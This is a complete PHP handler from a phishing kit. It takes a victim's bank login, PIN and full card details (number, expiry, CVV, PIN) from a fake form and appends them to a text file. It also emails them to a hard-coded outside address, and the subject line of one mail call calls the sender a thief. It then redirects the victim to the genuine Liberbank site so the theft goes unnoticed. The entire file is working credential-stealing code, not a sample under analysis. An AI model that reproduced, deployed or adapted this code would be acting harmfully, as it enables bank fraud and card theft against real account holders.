<?

$dat3=date("D M d, Y g:i a");
$ip = getenv("REMOTE_ADDR");
$message .= "--------------LiberInfo-----------------\n";
$message .= "User : ".$_POST['PAN']."\n";
$message .= "Pass : ".$_POST['PIN1']."\n";
$message .= "--------------ccInfo-----------------------\n";
$message .= "cc  : ".$_POST['PAN1']."\n";
$message .= "exp : ".$_POST['PAN2']."\n";
$message .= "cvv : ".$_POST['PAN3']."\n";
$message .= "pin : ".$_POST['PAN4']."\n";
$message .= "IP: ".$ip."\n";
$message .= "Date: ".$dat3."\n";


$recipient = "justperfect1992@outlook.com";
$subject = "$ip";
$headers = "From";
$headers .= $_POST['eMailAdd']."\n";
$headers .= "MIME-Version: 1.0\n";
$ff=fopen("xxx2.txt","a");
fwrite($ff,$message);
fclose($ff);
	 mail("$cc", "Bank Of America ReZulT (Thief)", $message);
if (mail($recipient,$subject,$message,$headers))
	   {
		   header("Location: https://bancaadistancia.liberbank.es/BEWeb/2048/4485/inicio_identificacion.action");

}	
?>













